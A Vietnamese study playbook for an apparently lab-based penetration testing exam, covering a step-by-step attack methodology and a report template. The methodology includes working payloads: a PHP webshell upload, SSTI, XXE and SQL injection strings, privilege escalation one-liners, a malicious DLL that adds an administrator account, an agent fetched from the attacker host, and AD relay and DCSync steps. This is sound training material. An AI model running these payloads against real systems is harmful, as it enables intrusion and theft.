# ONTHI 2026 - TAT CA TAI LIEU (ALL IN ONE)


---
# FILE: 00_MASTER_STEP_BY_STEP.md
---

# 00. LỘ TRÌNH THI TỪNG BƯỚC - LÀM THEO ĐÚNG THỨ TỰ

> Đây là tài liệu chính. Mở file này trước, làm tuần tự từ Bước 0 -> Bước 12.
> Khi cần tra sâu: `13_DAU-HIEU_NHAN-DIEN-CVE.md`, `14_TUNNEL_SSH_VA_AD.md`, `17_POC_TUNING_VA_CHAY_OFFLINE.md`, `18_POC_2026_MO_RONG.md`, `19_MSFVENOM_PAYLOADS.md`.
> Khi cần lệnh tool: `15_TOOLS_REFERENCE.md`.

## Bản đồ 1 trang

```
BƯỚC 0  Setup (5')
BƯỚC 1  Quét mạng, lập danh sách host (5-10')
BƯỚC 2  Recon từng host DMZ: nmap -p- + UDP + service (15')
BƯỚC 3  Web/service enum: path, source, version, share, creds (15')
BƯỚC 4  Chọn & khai thác initial access (20-30')
BƯỚC 5  Shell -> post-enum Linux (10-15')
BƯỚC 6  Linux privesc -> root (15-30')
BƯỚC 7  Root recon -> tìm subnet/creds -> pivot lớp 1 (15')
BƯỚC 8  Scan nội bộ -> internal Linux -> root (30-45'/máy)
BƯỚC 9  Windows workstation -> user -> SYSTEM (45-60')
BƯỚC 10 Pivot lớp 2 -> AD enum -> ADCS/BadSuccessor/Certighost/RBCD -> DA (60-90')
BƯỚC 11 Flags + bằng chứng + báo cáo (30-60')
```

Quy ước: `<IP>` = target, `<KALI>` = IP Kali, `<PIVOT_IP>` = IP pivot, `<DC>` = IP DC, `<DOMAIN>` = domain, `<USER>/<PASS>` = credential, `<LHOST>/<LPORT>` = listener.

---

## BƯỚC 0 - Setup (5 phút)

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026
./check_env.sh
mkdir -p notes flags scans
cp vars.example.sh vars.sh
nano vars.sh
source vars.sh
```

Kiểm tra nhanh:

```bash
ip a; ip route; cat /etc/resolv.conf
which nmap nxc certipy-ad evil-winrm proxychains4 chisel ligolo-proxy sshpass sshuttle
```

**Ghi chú:** mở sẵn 4 terminal: recon, exploit, listener, notes.

---

## BƯỚC 1 - Quét mạng & danh sách host (5-10 phút)

```bash
arp-scan -l
nmap -sn $DMZ_SUBNET -oG notes/hosts.gnmap
grep "Status: Up" notes/hosts.gnmap
# hoặc
./scripts/scan_range.sh $DMZ_SUBNET
```

**Quan sát:**
- Host cùng subnet Kali = DMZ.
- Nếu chỉ 1-2 host -> đó là điểm vào.
- Ghi lại IP, MAC, hostname (nếu có).

**Làm tiếp:** chuyển sang BƯỚC 2 cho từng host DMZ.

---

## BƯỚC 2 - Recon từng host DMZ (15 phút/host)

```bash
export IP=192.168.x.11
mkdir -p scans/$IP && cd scans/$IP

nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp $IP
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
echo "OPEN: $ports"
nmap -Pn -n -p$ports -sCV -O --version-all --script default,vuln -oA services $IP
nmap -Pn -sU --top-ports 100 -sV --version-light -oA udp $IP
```

**Quan sát port -> dịch vụ:**

| Port | Dịch vụ | Việc cần làm |
|---|---|---|
| 21 | FTP | `nxc ftp`, anonymous, hydra |
| 22 | SSH | `nxc ssh`, thử creds/key |
| 80/443/8080/8090/8181/8888 | HTTP | BƯỚC 3 |
| 88/389/636/3268/445 | AD/SMB | `nxc smb/ldap`, BloodHound |
| 111/2049 | NFS | `showmount -e`, mount |
| 161/udp | SNMP | `snmpwalk -v2c -c public` |
| 445/139 | SMB | `nxc smb --shares`, enum4linux |
| 3306/1433/5432 | DB | default creds, nxc |
| 3389/5985/5986 | RDP/WinRM | `nxc rdp/winrm`, evil-winrm |
| 6379 | Redis | `redis-cli`, unauth |
| 8080/8111/50000 | Tomcat/TeamCity/SAP | CVE tương ứng |

**Dấu hiệu cần ghi lại ngay:**
- `Apache/2.4.x`, `nginx`, `IIS`, `Tomcat`, `Jetty`
- `WordPress`, `Drupal`, `Joomla`, `Next.js`, `React`, `Craft`, `Roundcube`, `GitLab`
- `OpenSSH 9.x`, `vsftpd`, `ProFTPD`, `Wing FTP`
- `Samba`, `microsoft-ds`, `WinRM`, `ms-wbt-server`
- OS build (Windows), kernel (Linux)

**Làm tiếp:** BƯỚC 3.

---

## BƯỚC 3 - Web/service enum (15 phút/host)

### 3.1 Web fingerprint

```bash
whatweb -a 3 http://$IP
curl -skI http://$IP
curl -sk http://$IP | head -100
curl -sk http://$IP/robots.txt
curl -sk http://$IP/sitemap.xml
curl -sk http://$IP/.env
curl -sk http://$IP/.git/HEAD
nikto -h http://$IP -C all -o nikto.txt
```

### 3.2 Path brute force

```bash
gobuster dir -u http://$IP -w /usr/share/dirb/wordlists/common.txt \
  -x php,html,txt,bak,old,zip,js,json,xml,config,php.bak -t 30 -o gobuster.txt

ffuf -u http://$IP/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt \
  -fc 404 -t 30 -o ffuf.json

feroxbuster -u http://$IP -w /home/kali/OnThi_2026/wordlists/seclists/raft-medium-directories.txt \
  -x php,txt,bak,zip,js,json -o ferox.txt
```

### 3.3 Quan sát gì để chọn hướng?

| Quan sát | Kết luận | Hướng |
|---|---|---|
| `Server: Apache/2.4.58`, `PHP/8.4.26` | LAMP | PHP2Shell, LFI, upload, backup config |
| `X-Powered-By: ASP.NET`, `.aspx` | IIS/.NET | NemesIIS, IIS CVE |
| `/_next/`, `__NEXT_DATA__` | Next.js | CVE-2025-29927, React2Shell |
| `wp-content`, `wp-login.php` | WordPress | wpscan, plugin CVE, wp-config.bak |
| `sites/default/files`, `Drupal` | Drupal | droopescan, Drupalgeddon2 |
| `administrator`, `option=com_` | Joomla | joomscan, CVE-2023-23752 |
| `JSESSIONID`, `/manager/html` | Tomcat | default tomcat:s3cret, WAR, CVE-2025-24813/2026-34486 |
| `X-Jenkins`, `/script` | Jenkins | CVE-2024-23897, script console |
| `_gitlab_session` | GitLab | CVE-2026-85706, CVE-2026-19478 |
| `CraftSessionId` | Craft CMS | CVE-2025-32432 |
| `roundcube_sessid` | Roundcube | CVE-2025-49113 |
| `/certsrv/` | ADCS | ESC8, Certighost |
| Upload form | Upload | Content-Type bypass, webshell |
| Fetch URL / ping | SSRF/CMD | SSRF, command injection |
| XML upload | XXE | XXE |
| Template editor | SSTI/RCE | Jinja2/FreeMarker/PHP eval |
| JWT cookie | JWT | sửa role, weak key |
| GraphQL | GraphQL | introspection, hidden mutation |
| S3 URL | S3 | `curl https://bucket.s3.amazonaws.com/` |
| Backup/config file | Leak | `wp-config.php.bak`, `config.php.bak`, `.env`, `db.sql` |

### 3.4 Source / JS

```bash
curl -sk http://$IP/ | grep -oE 'src="[^"]+\.js[^"]*"' | sort -u
curl -sk http://$IP/static/app.js | tee app.js
grep -oiE '"/[a-zA-Z0-9_./?=&-]+"|/api/[a-zA-Z0-9_/-]+' app.js | sort -u
```

### 3.5 SMB / FTP / NFS / SNMP / Redis

```bash
nxc smb $IP -u '' -p '' --shares --users
smbclient -L //$IP -N
enum4linux -a $IP | tee enum4linux.txt
nxc ftp $IP -u anonymous -p ''
showmount -e $IP
snmpwalk -v2c -c public $IP
redis-cli -h $IP info
```

**Làm tiếp:** BƯỚC 4.

---

## BƯỚC 4 - Chọn & khai thác initial access (20-30 phút)

### 4.1 Nếu là CVE web đã biết

```bash
searchsploit <product> <version>
nuclei -u http://$IP -tags cve -severity critical,high
```

Chạy PoC tương ứng trong `PoC/` hoặc `PoC/cve_exps/`. Xem bảng `18_POC_2026_MO_RONG.md` và `13_DAU-HIEU_NHAN-DIEN-CVE.md`.

### 4.2 Nếu là login form

```text
admin' -- -
admin' OR 1=1 -- -
' OR '1'='1' -- -
admin/admin, admin/password, admin/admin123, admin/123456
```

```bash
timeout 300 hydra -l admin -P /home/kali/OnThi_2026/wordlists/top1k.txt \
  http://$IP/login.php -s 80 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid" -t 10 -f -V
```

### 4.3 Nếu có upload

```bash
cat > shell.php <<'EOF'
<?php system($_GET['cmd']); ?>
EOF
curl -sk -F "file=@shell.php;type=image/jpeg;filename=shell.php" http://$IP/upload.php
curl -sk "http://$IP/uploads/shell.php?cmd=id"
```

Thử: `shell.php.jpg`, `shell.phtml`, `shell.phar`, `GIF89a;<?php ... ?>`, `.htaccess`.

### 4.4 Nếu có fetch URL / SSRF

```bash
curl -sk "http://$IP/fetch?url=http://127.0.0.1:80/"
curl -sk "http://$IP/fetch?url=file:///etc/passwd"
```

Đọc JS tìm endpoint nội bộ -> đọc config -> login admin -> diagnostics/ping -> command injection.

### 4.5 Nếu có SSTI

```text
{{7*7}}
{{config}}
${"freemarker.template.utility.Execute"?new()("id")}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

### 4.6 Nếu có XML upload (XXE)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

### 4.7 Nếu có JWT

```bash
echo '<JWT>' | cut -d. -f2 | base64 -d 2>/dev/null
# sửa role -> admin, ký lại nếu có key
python3 -c 'import jwt; print(jwt.encode({"role":"admin"}, "<KEY>", algorithm="HS256"))'
```

### 4.8 Nếu có GraphQL

```json
{"query":"{__schema{types{name fields{name}}}}"}
{"query":"{__schema{mutationType{fields{name}}}}"}
```

### 4.9 Nếu có S3 bucket

```bash
curl -s "https://BUCKET.s3.amazonaws.com/"
curl -s "https://BUCKET.s3.amazonaws.com/.env"
curl -s "https://BUCKET.s3.amazonaws.com/Notice.txt"
```

### 4.10 Nếu có creds

```bash
nxc ssh $IP -u $USER -p $PASS
nxc smb $IP -u $USER -p $PASS
nxc winrm $IP -u $USER -p $PASS
nxc ftp $IP -u $USER -p $PASS
ssh $USER@$IP
```

**Dấu hiệu thành công:** shell `id`/`whoami`, webshell trả output, `Pwn3d!`.
**Làm tiếp:** BƯỚC 5.

---

## BƯỚC 5 - Shell & post-enum Linux (10-15 phút)

```bash
id; whoami; hostname; uname -a; cat /etc/os-release
ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
cat /etc/passwd; cat /etc/shadow 2>/dev/null
sudo -l; sudo -V 2>/dev/null | head -3
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
ps aux; ss -tunap
env; history; cat ~/.bash_history 2>/dev/null
ls -la /home /root /opt /tmp /var/backups /var/www 2>/dev/null
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' \) 2>/dev/null
```

**Lưu ngay:** output vào `/tmp/post_enum.txt`; tìm flag user.

**Làm tiếp:** BƯỚC 6.

---

## BƯỚC 6 - Linux privesc (15-30 phút)

**Cây quyết định:**

1. `sudo -l` NOPASSWD -> GTFOBins (tar/find/vim/nano/python/awk/env/...).
2. SUID/capabilities -> GTFOBins.
3. Creds trong config/history/backup -> `su`/`ssh`.
4. Cron/systemd writable -> chèn lệnh.
5. Kernel -> CopyFail/DirtyFrag/Fragnesia/DirtyClone/CVE-2024-1086.
6. `sudo -V` 1.9.14-1.9.17 -> CVE-2025-32463.
7. NFS no_root_squash / docker / lxd / passwd writable.

**Lệnh nhanh:**

```bash
# sudo tar
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# sudo find
sudo find . -exec /bin/sh \; -quit

# sudo python
sudo python3 -c 'import os; os.system("/bin/sh")'

# SUID bash
bash -p

# cap_dac_read_search
gawk '1' /etc/sudoers

# cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'

# kernel CopyFail (dùng bản local, không cần Internet)
cp /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py /tmp/cf.py
python3 /tmp/cf.py

# DirtyFrag
gcc -O0 -Wall -o exp exp.c -lutil && ./exp

# Fragnesia C
gcc -O2 -w fragnesia.c -o exp && ./exp; /usr/bin/su

# DirtyClone
gcc -O2 -o dc CVE-2026-43503.c && ./dc

# CVE-2024-1086 (upload thư mục PoC/CVE-2024-1086 từ Kali sang target trước)
cd /tmp/CVE-2024-1086 && make && ./exploit

# sudo chroot
/home/kali/OnThi_2026/PoC/CVE-2025-32463-sudo-chwoot/sudo-chwoot.sh
```

**Dấu hiệu thành công:** `id` = uid=0(root), đọc được `/root/proof.txt`.

**Làm tiếp:** BƯỚC 7.

---

## BƯỚC 7 - Root recon & pivot lớp 1 (15 phút)

```bash
ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
cat /proc/net/arp; ss -tunap
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.kdbx' -o -name '.env' 2>/dev/null
grep -RInE 'pass(word)?|secret|token|api[_-]?key' /opt /var/www /home /etc 2>/dev/null | head -100
cat /root/proof.txt 2>/dev/null
```

**Dấu hiệu subnet mới:** `ip route` có route lạ, `ip a` có NIC thứ 2, ARP có host lạ.

**Dựng Ligolo (khuyến nghị):**

```bash
# Kali
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Target Linux (upload agent-linux)
wget http://<KALI>:8000/tools/ligolo/agent-linux -O /tmp/agent
chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Ligolo console: session -> 1 -> ifconfig -> start
sudo ip route add <SUBNET>/24 dev ligolo
```

**Nếu không Ligolo:** SSH `-D`, Chisel `R:socks`, sshuttle, socat (xem `14_TUNNEL_SSH_VA_AD.md`).

**Làm tiếp:** BƯỚC 8.

---

## BƯỚC 8 - Scan nội bộ & internal Linux (30-45 phút/máy)

```bash
nmap -sn <INTERNAL_SUBNET> -oG notes/internal.gnmap
grep "Status: Up" notes/internal.gnmap
nmap -Pn -n -p- --min-rate 3000 -T4 <INTERNAL_IP> -oA scans/int_<IP>
```

Lặp lại BƯỚC 2-6 cho từng máy nội bộ.

**Tìm creds Windows/AD:**

```bash
grep -RInE 'domain|pass|user|smb|ldap' /etc /opt /var/www /home 2>/dev/null | head -100
find / -iname '*.kdbx' -o -iname '*.rdp' -o -iname '*vnc*' -o -iname '*unattend*' 2>/dev/null
cat /etc/krb5.conf /etc/samba/smb.conf 2>/dev/null
hostname -f; realm list 2>/dev/null; klist 2>/dev/null
```

**Dấu hiệu domain-joined:** `/etc/krb5.conf`, `realm list`, hostname có domain, DNS trỏ DC.

**Làm tiếp:** BƯỚC 9 (Windows) hoặc BƯỚC 10 (AD).

---

## BƯỚC 9 - Windows workstation (45-60 phút)

### 9.1 Truy cập

```bash
nxc winrm $WIN_IP -u $USER -p $PASS
nxc rdp $WIN_IP -u $USER -p $PASS
evil-winrm -i $WIN_IP -u $USER -p $PASS
evil-winrm -i $WIN_IP -u $USER -H <NTHASH>
xfreerdp3 /v:$WIN_IP /u:$USER /p:$PASS /cert:ignore +clipboard
```

### 9.2 Enum

```cmd
whoami /all
whoami /priv
hostname
systeminfo
wmic os get caption,version,buildnumber
ipconfig /all
net user
net localgroup administrators
cmdkey /list
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

```powershell
powershell -ep bypass -nop
Get-CimInstance Win32_Service | Select Name,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
```

### 9.3 Cây quyết định privesc

| Thấy | Làm gì |
|---|---|
| `SeImpersonatePrivilege` | `GodPotato.exe -cmd "cmd /c whoami"` / PrintSpoofer |
| Service unquoted path | Ghi exe vào thư mục cha, restart service |
| Service ACL yếu | `sc config binPath=...`, restart |
| Binary/folder ACL yếu | Thay binary, restart |
| DLL thiếu / thư mục writable | DLL hijack (mingw) |
| `AlwaysInstallElevated=1` | `msfvenom -f msi` -> `msiexec` |
| Creds trong unattend/PS history/config | `runas`, evil-winrm, psexec |
| Build Win10/11 mới | RoguePlanet, Dark Elevator, TrustedHive, afd.sys |
| Build Server 2019/2022/2025 | CLFS, ALPC, DWM, IKEEXT |

### 9.4 DLL hijacking nhanh

```bash
cat > evil.c <<'EOF'
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
  if (r == DLL_PROCESS_ATTACH) WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
  return TRUE;
}
EOF
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
```

Upload vào thư mục service/app -> restart service/trigger.

**Làm tiếp:** BƯỚC 10.

---

## BƯỚC 10 - Pivot lớp 2 & AD (60-90 phút)

### 10.1 Tunnel tới AD

- Ligolo session 2: agent trên internal -> `session 2 -> ifconfig -> start`; `sudo ip route add <AD_SUBNET> dev ligolo`.
- Hoặc SSH 2 lớp: `ssh -D 1080 -N -f user1@pivot1`; `ssh -o ProxyCommand="ssh -W %h:%p user1@pivot1" -D 1081 -N -f user2@pivot2`; proxychains 2 SOCKS.
- Hoặc Chisel/sshuttle/socat (xem `14` và `16`).

### 10.2 DNS + Kerberos

```bash
echo "<DC_IP> dc.<DOMAIN> <DOMAIN>" | sudo tee -a /etc/hosts
sudo ntpdate <DC_IP> 2>/dev/null || sudo rdate -n <DC_IP>
# hoặc dùng faketime nếu không có quyền
source /home/kali/OnThi_2026/env.sh
faketime '+1 hour' nxc smb <DC_IP> -u $USER -p $PASS
```

### 10.3 AD enum

```bash
nxc smb $DC_IP -u $USER -p $PASS
nxc ldap $DC_IP -u $USER -p $PASS --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb $DC_IP -u $USER -p $PASS --shares
bloodhound-python -u $USER -p $PASS -d $DOMAIN -ns $DC_IP -c All
certipy-ad find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -vulnerable -stdout
nxc ldap $DC_IP -u $USER -p $PASS -M adcs
nxc ldap $DC_IP -u $USER -p $PASS -M badsuccessor
nxc smb $DC_IP -u $USER -p $PASS -M ntlm_reflection
nxc smb $DC_IP -u $USER -p $PASS -M coerce_plus -o LISTENER=$KALI_IP
```

### 10.4 Cây quyết định AD

| Thấy | Làm gì |
|---|---|
| `certipy find` ESC1 | `certipy req -upn administrator@domain` -> `certipy auth` |
| `/certsrv/` + ESC8 | `ntlmrelayx --adcs --template DomainController` + coerce -> `certipy auth` |
| ESC17 | Request SAN theo certipy/SpecterOps |
| Server 2025 + badsuccessor | Tạo dMSA -> link Administrator -> TGT |
| ADCS + chưa patch 7/2026 | Certighost `certighost.py` -> `certipy auth` |
| LDAP signing + chưa patch 10/2026 | LDAP Switcheroo `CVE-2026-70229.py` |
| SMB signing off + DNS record | NTLM Reflection `CVE-2025-33073.py` |
| ACL: GenericAll/WriteDACL/ForceChangePassword | BloodHound -> impacket dacledit/owneredit/changepasswd |
| RBCD (MAQ > 0) | addcomputer + rbcd + getST |
| Có DA/replication | `impacket-secretsdump -just-dc` |
| Kerberoast/AS-REP | hashcat -> creds -> WinRM/RDP |

### 10.5 Flag AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
type C:\Users\Administrator\Desktop\proof.txt
```

**Làm tiếp:** BƯỚC 11.

---

## BƯỚC 11 - Flags, bằng chứng, báo cáo (30-60 phút)

```bash
# Linux
whoami; id; hostname; ip a; cat /home/<user>/local.txt; cat /root/proof.txt
# Windows
whoami /all; hostname; ipconfig /all; type C:\Users\<user>\Desktop\local.txt; type C:\Users\Administrator\Desktop\proof.txt
```

- Lưu flag vào `flags/flags.txt`.
- Chụp ảnh theo thứ tự: nmap, web, exploit, shell, privesc, flag.
- Điền báo cáo theo `00_CHIEN-LUOC-VA-BAO-CAO.md` / `Mau_Bao_Cao_Thi_2026.docx`.
- Kiểm tra đủ 12 flag (2/máy).

---

## BƯỚC 12 - Nếu bí: fallback

| Tình huống | Xử lý |
|---|---|
| Web không có CVE rõ | Backup/config/JS/S3; default creds; SQLi/LFI/upload |
| Brute quá 5 phút | Dừng; thử creds khác/default/credential reuse |
| Kernel PoC fail | Thử PoC khác; kiểm tra `uname -r`, userns; misconfig |
| Windows không SeImpersonate | Service/DLL/ACL/creds/kernel |
| AD không ADCS | BloodHound ACL, Kerberoast, RBCD, BadSuccessor, NTLM reflection |
| Không qua pivot 2 | SSH chain/Chisel/socat; kiểm tra route/DNS/firewall |
| Hết thời gian 1 máy | Ghi chú, chuyển máy khác, quay lại sau |

## Checklist cuối mỗi máy

- [ ] Flag user + flag root/SYSTEM.
- [ ] `ip a`/`ipconfig` đã lưu.
- [ ] Credentials đã thử lại trên mọi dịch vụ.
- [ ] Subnet mới đã scan.
- [ ] Screenshot đã chụp.
- [ ] Báo cáo đã ghi.


---
# FILE: 00_CHIEN-LUOC-VA-BAO-CAO.md
---

# 00. CHIẾN LƯỢC, 12 FLAG VÀ MẪU BÁO CÁO

## 1. Đọc đề và suy ra kiến trúc mạng

Đề: **6 máy (4 Linux, 2 Windows, trong đó 1 AD), không BOF, có DLL hijacking, có proxy 2 lớp, DMZ -> Nội bộ -> AD, 12 flag, CVE sau 2023, kernel LPE bằng PoC không restart, Linux có gcc, dùng x86_64-w64-mingw32-gcc, không enum vhost/subdomain.**

Sơ đồ tư duy thường gặp:

```
Kali (192.168.x.100)
  |
  |  (Lớp DMZ)
  v
[DMZ-01 Linux Web]  <-- foothold: web CVE / misconfig / creds
  |  user -> kernel LPE (CopyFail / DirtyFrag / DirtyClone / Fragnesia)
  |  root: đọc config, creds, ip a, route -> phát hiện subnet nội bộ
  |
  |  (Pivot lớp 1: Ligolo-ng / Chisel / SSH -D)
  v
[Nội bộ - Linux 2/3]  <-- web nội bộ, dịch vụ, SMB/NFS/SNMP/Redis/DB
  |  user -> root
  |  creds -> pivot lớp 2 / credential reuse
  |
  |  (Pivot lớp 2: Ligolo session 2 / SSH dynamic chain / socat)
  v
[Windows Workstation]  <-- WinRM/RDP/SMB, DLL hijacking, service, SeImpersonate
  |  user -> SYSTEM (service/DLL/privilege/kernel)
  |
  v
[AD Domain Controller] <-- ADCS ESC8/ESC1, BadSuccessor, Certighost, RBCD, DCSync
  |  domain user -> Domain Admin -> 2 flag cuối
```

Các biến thể có thể xảy ra:
- DMZ có 1-2 máy; máy DMZ thứ hai là bước đệm (jump host) trước khi vào nội bộ.
- Nội bộ có 2-3 Linux, trong đó 1 máy làm bridge sang AD.
- Windows workstation có thể nằm cùng subnet nội bộ hoặc subnet riêng; AD DC nằm subnet riêng ("2 lớp proxy").
- Flag thứ 2 của Windows/AD thường ở Desktop của Administrator (SYSTEM) hoặc trong `C:\Users\Administrator\Desktop\proof.txt`.

## 2. 12 FLAG: vị trí và cách tìm

Mỗi máy 2 flag: **user flag** (quyền user) + **root/SYSTEM flag** (quyền cao nhất).

### Linux

```bash
# Tìm nhanh
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' -o -iname 'user.txt' -o -iname 'root.txt' \) 2>/dev/null
cat /home/*/local.txt /home/*/user.txt /root/proof.txt /root/root.txt /root/flag.txt 2>/dev/null
ls -la /home /root /opt /tmp /var/backups 2>/dev/null
```

Vị trí hay gặp:
- `/home/<user>/local.txt` hoặc `/home/<user>/user.txt`
- `/home/<user>/Desktop/local.txt`
- `/root/proof.txt` hoặc `/root/root.txt` hoặc `/root/flag.txt`
- `/home/<user>/flag.txt`, `/opt/flag.txt`, `/var/flag.txt`

### Windows / AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue |
  Select-Object FullName,Length,LastWriteTime

cmd /c dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
cmd /c type C:\Users\*\Desktop\*.txt 2>nul
```

Vị trí hay gặp:
- `C:\Users\<user>\Desktop\local.txt`
- `C:\Users\Administrator\Desktop\proof.txt`
- `C:\Users\<user>\Documents\flag.txt`
- `C:\flag.txt`, `C:\Users\Public\flag.txt`
- AD DC: `C:\Users\Administrator\Desktop\proof.txt` và file của user thường (hoặc ngược lại).

### Lưu ý

- Chụp màn hình `cat flag` + `whoami`/`id` + `hostname` + `ip a`/`ipconfig` để làm bằng chứng.
- Ghi flag vào file riêng: `/home/kali/OnThi_2026/flag.txt` (hoặc `notes/flags.md`).
- Không sửa/xóa flag. Không đổi mật khẩu Administrator/root nếu không cần thiết.

## 3. Quy trình 7 bước cho mỗi máy

1. **Recon**: `nmap -p- -sCV` + UDP top ports; lưu output.
2. **Enum dịch vụ**: HTTP path/source/JS/backup; SMB share; FTP; NFS; SNMP; Redis; DB; LDAP.
3. **Initial access**: CVE web/dịch vụ, default creds, brute force (timebox), credential reuse.
4. **Shell & post-enum**: `whoami`, `id`, `hostname`, `ip a`, `sudo -l`, SUID/cap, cron, service, config, history, network, secrets.
5. **Privilege escalation**: misconfig/GTFOBins hoặc kernel PoC; lấy flag thứ 2.
6. **Root recon**: tìm creds mới, SSH key, config, share, subnet mới; pivot sang máy kế.
7. **Ghi chép**: command, output, screenshot, flag, thời gian.

## 4. Phân bổ thời gian (gợi ý)

| Giai đoạn | Thời lượng gợi ý | Ghi chú |
|---|---|---|
| Recon toàn bộ DMZ | 10-15 phút | `nmap -p-` tất cả máy DMZ |
| DMZ foothold + root | 30-45 phút | ưu tiên CVE web rõ ràng |
| Pivot lớp 1 + scan nội bộ | 15-20 phút | Ligolo/Chisel, `nmap -sn` + `-p-` |
| 2-3 Linux nội bộ | 30-45 phút/máy | dùng credential reuse, CVE mới |
| Windows workstation | 45-60 phút | service/DLL/SeImpersonate |
| AD DC | 60-90 phút | ADCS/BadSuccessor/Certighost/RBCD |
| Viết báo cáo + chụp ảnh | 30-60 phút | làm song song, không để cuối |

**Quy tắc timebox**: nếu một hướng (brute force, một CVE, một service) quá 5-10 phút không tiến triển -> ghi chú lại, chuyển hướng khác. Bruteforce tối đa 5 phút/lần (máy yếu 10 phút). Không spam lockout.

## 5. Sổ tay ghi chép (copy vào notes)

```
### HOST: <hostname> / <IP>
- Vai trò: DMZ / Internal / Windows / AD
- OS/version:
- Ports/services:
- Web paths / versions:
- Credentials tìm được:
- CVE / PoC đã thử:
- User flag: <path> = <flag>
- Root/SYSTEM flag: <path> = <flag>
- Subnet/route mới:
- Pivot đã dựng:
- Ghi chú khác:
```

## 6. MẪU BÁO CÁO (theo mẫu đề cung cấp)

```text
BÁO CÁO
Kết quả khai thác mục tiêu

I. THÔNG TIN CHUNG
1. Thông tin máy tính truy cập
   IP: 192.168.x.100

2. Thông tin mục tiêu
   a) Mục tiêu 1 (Web 01)
      - IP mục tiêu:
      - Công nghệ, dịch vụ:
      - Vai trò: Là mục tiêu bề mặt để tấn công khai thác mục tiêu trong mạng nội bộ
        (Hoặc là mục tiêu nội bộ, tấn công khai thác từ mục tiêu ...)
   b) Mục tiêu 2
      ...
   ...
   Tổng quan khai thác:
   Mục tiêu này được khai thác theo đúng phương pháp luận OSCP, bắt đầu từ thu thập
   thông tin, liệt kê dịch vụ, khai thác truy cập ban đầu, thu thập thông tin sau khi
   xâm nhập vào hệ thống, leo thang đặc quyền và thu thập bằng chứng.

II. CHI TIẾT KẾT QUẢ TẤN CÔNG, KHAI THÁC
(ví dụ bên dưới chỉ mô tả những phần cốt lõi nhất, thí sinh trong kỳ thi cần mô tả
chi tiết từng bước, càng chi tiết càng tốt)

1. Mục tiêu 1 (Web 01: 192.168.x.11)
   a) Thu thập thông tin
      Lệnh quét cổng được sử dụng:
      └─$ nmap -p- -sCV <IP>
      Hình 1: Kết quả quét cổng
      Các công cụ khác....
      Hình 2: Kết quả....

   b) Truy cập ban đầu (Initial Access)
      Truy cập mục tiêu...
      Dựa trên kết quả liệt kê dịch vụ, lỗ hổng chính được xác định là ...
      Hình 3: Phát hiện lỗ hổng...
      Phương pháp khai thác: ....
      Hình 4: Khai thác thành công truy cập ban đầu
      Tiếp tục khai thác, duy trì shell...

   c) Thu thập thông tin sau khi xâm nhập vào hệ thống (Post-Exploitation Enumeration)
      - Xác định quyền hiện tại:
      - Tìm đường leo thang đặc quyền:
      - Thu thập credential/secrets:
      - Chuẩn bị pivot/lateral movement:

   d) Leo thang đặc quyền (Privilege Escalation)
      Sau khi có quyền user, tiến hành kiểm tra leo thang đặc quyền bằng công cụ ....
      (ghi rõ công cụ, poc gì).
      Hình 5: Mô tả công cụ...
      Lỗ hổng được phát hiện là ...
      Hình 6: Quyền Administrator/root

   e) Thu thập bằng chứng
      local.txt:
      proof.txt:
      Hình 7: Nội dung local.txt / proof.txt
```

### Gợi ý viết từng phần

**a) Thu thập thông tin**
- Dán lệnh nmap đầy đủ, kết quả các port, version, OS.
- Liệt kê công cụ đã dùng: `whatweb`, `gobuster/ffuf/feroxbuster`, `wpscan`, `nmap NSE`, `smbclient`, `enum4linux`, `nxc`, `ldapsearch`, `bloodhound-python`, `certipy`.
- Với mỗi phát hiện: nêu rõ URL/path/version dẫn đến lỗ hổng.

**b) Truy cập ban đầu**
